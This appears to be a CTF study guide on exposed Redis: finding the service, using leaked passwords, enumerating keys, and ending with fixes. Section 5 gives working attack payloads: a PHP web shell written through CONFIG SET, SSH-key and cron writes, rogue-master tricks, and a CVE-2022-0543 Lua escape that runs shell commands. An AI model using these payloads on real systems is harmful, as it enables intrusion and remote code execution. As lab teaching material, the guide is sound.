# Redis (TCP 6379)

In-memory key/value store used as cache, queue, session store, "provisioning"/config store.
It speaks a **plain-text protocol** — you do not need `redis-cli`, `nc` or Python is enough.
In CTFs it shows up as: the password leaks somewhere (`.env`, `.bash_history`, backup, config,
SNMP process args), then you log in to Redis and read the keys.

**Signs**: `REDIS_PASSWORD=`, `REDIS_URL=redis://:pw@host:6379/0`, `requirepass`, `redis-cli -a …`
in a shell history, key names like `provisioning:*`, `session:*`, `cache:*`, port 6379 (or any odd
port) open, words "cache", "queue", "relay", "sync" in the app.

## 1. Find it
```bash
nmap -p- --min-rate 2000 -sV <host>            # 6379/tcp open redis  (may be on an odd port)
nmap -p 6379 --script redis-info <host>
```
Not on the web host? Try every **hostname from the leaks** (`.env`, `.bash_history`, `/status`,
`/etc/hosts` via LFI…) and the `<name>.<chall>.chal.deti` pattern: `redis.`, `cache.`, `edge.`,
`dl-edge01` … The `-h` in a leaked `redis-cli` line is the host; no `-h` = the same machine as the
app (then reach it from the web host only: [SSRF](../05-injection/ssrf.md) with `gopher://`).

## 2. Is it vulnerable? (confirm)
```bash
printf 'PING\r\n' | nc -w 3 host 6379
```
| Reply | Means |
|---|---|
| `+PONG` | **no password** → read everything now |
| `-NOAUTH Authentication required.` | password set → find it in the leaks |
| `-WRONGPASS invalid username-password pair` | wrong password (or needs a username: `AUTH default <pw>`) |
| `-DENIED Redis is running in protected mode` | only localhost may talk to it → SSRF |
| nothing / connection refused | wrong host/port, or not exposed to you |

## 3. Talk to it

**redis-cli** (if installed): `redis-cli -h host -p 6379 -a 'pw'` then `PING`, `KEYS *` …
(`--user u --pass pw` for Redis 6+ ACL users; `--no-auth-warning` hides the warning.)

**netcat** — Redis accepts **inline commands**: one command per line, words separated by spaces,
each line ending in `\r\n`. The two classic mistakes are forgetting `AUTH` first and `nc` closing
before the answer arrives:
```bash
printf 'AUTH d1nastia-r3dis\r\nPING\r\nKEYS *\r\n' | nc -w 3 host 6379     # -w 3 / -q 2: wait for the reply
( printf 'AUTH pw\r\nKEYS *\r\n'; sleep 2 ) | nc host 6379                  # same idea, any nc
nc host 6379                       # interactive: type AUTH pw <Enter>, KEYS * <Enter> …
```
**bash only** (no nc): 
```bash
exec 3<>/dev/tcp/host/6379; printf 'AUTH pw\r\nKEYS *\r\n' >&3; timeout 2 cat <&3
```
**Python** (this repo, no deps, handles all key types):
```bash
python scripts/network/redis_client.py host:6379 -a 'pw' --info          # version, DBs, config dir
python scripts/network/redis_client.py host:6379 -a 'pw' --dump          # every key of every DB
python scripts/network/redis_client.py host:6379 -a 'pw' -x 'GET provisioning:last_sync'
```

**Reading the replies** (RESP): first character = type.

| Starts with | Type | Example |
|---|---|---|
| `+` | OK / status | `+OK`, `+PONG` |
| `-` | error | `-NOAUTH …`, `-WRONGTYPE …` |
| `:` | integer | `:3` |
| `$` | string: `$<length>` then the bytes on the next line (`$-1` = nil) | `$17` / `2026-11-08T22:14Z` |
| `*` | array: `*<count>` then that many elements | `*2` / `$4` / `key1` / `$4` / `key2` |

## 4. Enumerate (what to type, in order)
```
INFO server                 version (Redis 7 blocks CONFIG SET dir by default — see §5)
INFO keyspace               db0:keys=5  db3:keys=1   ← keys can live in OTHER databases
SELECT 3                    switch database (0–15)
SCAN 0 MATCH * COUNT 1000   list keys (use this if KEYS is renamed/disabled)
KEYS *                      list keys (simple; the history may show a pattern: KEYS provisioning:*)
TYPE <key>                  which read command to use ↓
```
| `TYPE` says | Read it with |
|---|---|
| `string` | `GET key` |
| `hash` | `HGETALL key` |
| `list` | `LRANGE key 0 -1` |
| `set` | `SMEMBERS key` |
| `zset` | `ZRANGE key 0 -1 WITHSCORES` |
| `stream` | `XRANGE key - +` |

`-WRONGTYPE Operation against a key holding the wrong kind of value` = you used `GET` on a
hash/list → run `TYPE` and use the table. Also: `CONFIG GET *` (dir, dbfilename, requirepass),
`CLIENT LIST` (other clients' IPs = other hosts), `ACL LIST` (other users and their rules).

**Read the leaked history as a recipe**: every command the admin ran is a hint. `SCAN --pattern
'provisioning:*'` = the interesting keys; `GET`/`SET provisioning:last_sync` = the app **reads** that
key, so its value (or a key next to it) matters, and changing it may change what a web page shows
(→ the value may be rendered by `/status` or the admin panel: test it for XSS/SSTI).

## 5. Write access → RCE (if reading keys gave no flag)
```
CONFIG SET dir /var/www/html          # web root (find it: LFI, error paths, INFO server "executable")
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET['c']); ?>"
SAVE                                  # → http://host/shell.php?c=cat+/flag/flag
```
Same trick: `dir /root/.ssh` + `dbfilename authorized_keys` + your key surrounded by `\n\n`;
`dir /var/spool/cron/crontabs` + a cron line. Redis ≥ 7 has `enable-protected-configs no` by
default → `-ERR CONFIG SET failed … protected config` = not this way.
Others: `MODULE LOAD /path/evil.so`, `SLAVEOF <your ip> 6379` rogue-master (redis-rogue-server),
Debian Lua escape CVE-2022-0543:
```
EVAL 'local l=package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0","luaopen_io"); local io=l(); local f=io.popen("cat /flag/flag"); local r=f:read("*a"); f:close(); return r' 0
```
`EVAL "return redis.call('keys','*')" 0` also lists keys when `KEYS` is renamed.

## Why it happens
Redis was designed for trusted networks: one shared password (or none), every client can read
and write every key, and `CONFIG` can move where the database is saved on disk. Exposing the port
and leaking the password (in a backup, `.env` or shell history) gives full access to the data.
```
# redis.conf
bind 0.0.0.0              ← listens on every interface
requirepass d1nastia-r3dis   ← the only protection, and it leaked in /backup/.env
```

## Fix
- Bind to localhost / private network only, firewall 6379; `protected-mode yes`.
- Strong secret from a secrets manager; ACL users with least privilege (`-@dangerous`, no `CONFIG`).
- Never ship `.env` / shell history in backups or the web root.

**Explain it (exam)**: "Exposed Redis with a leaked password (CWE-200/CWE-284): the public backup's
`.env` contained `REDIS_PASSWORD`; with `AUTH` the service gave read access to every key (here the flag/secrets). Fix: not exposing Redis, ACLs, and keeping secrets out of backups."
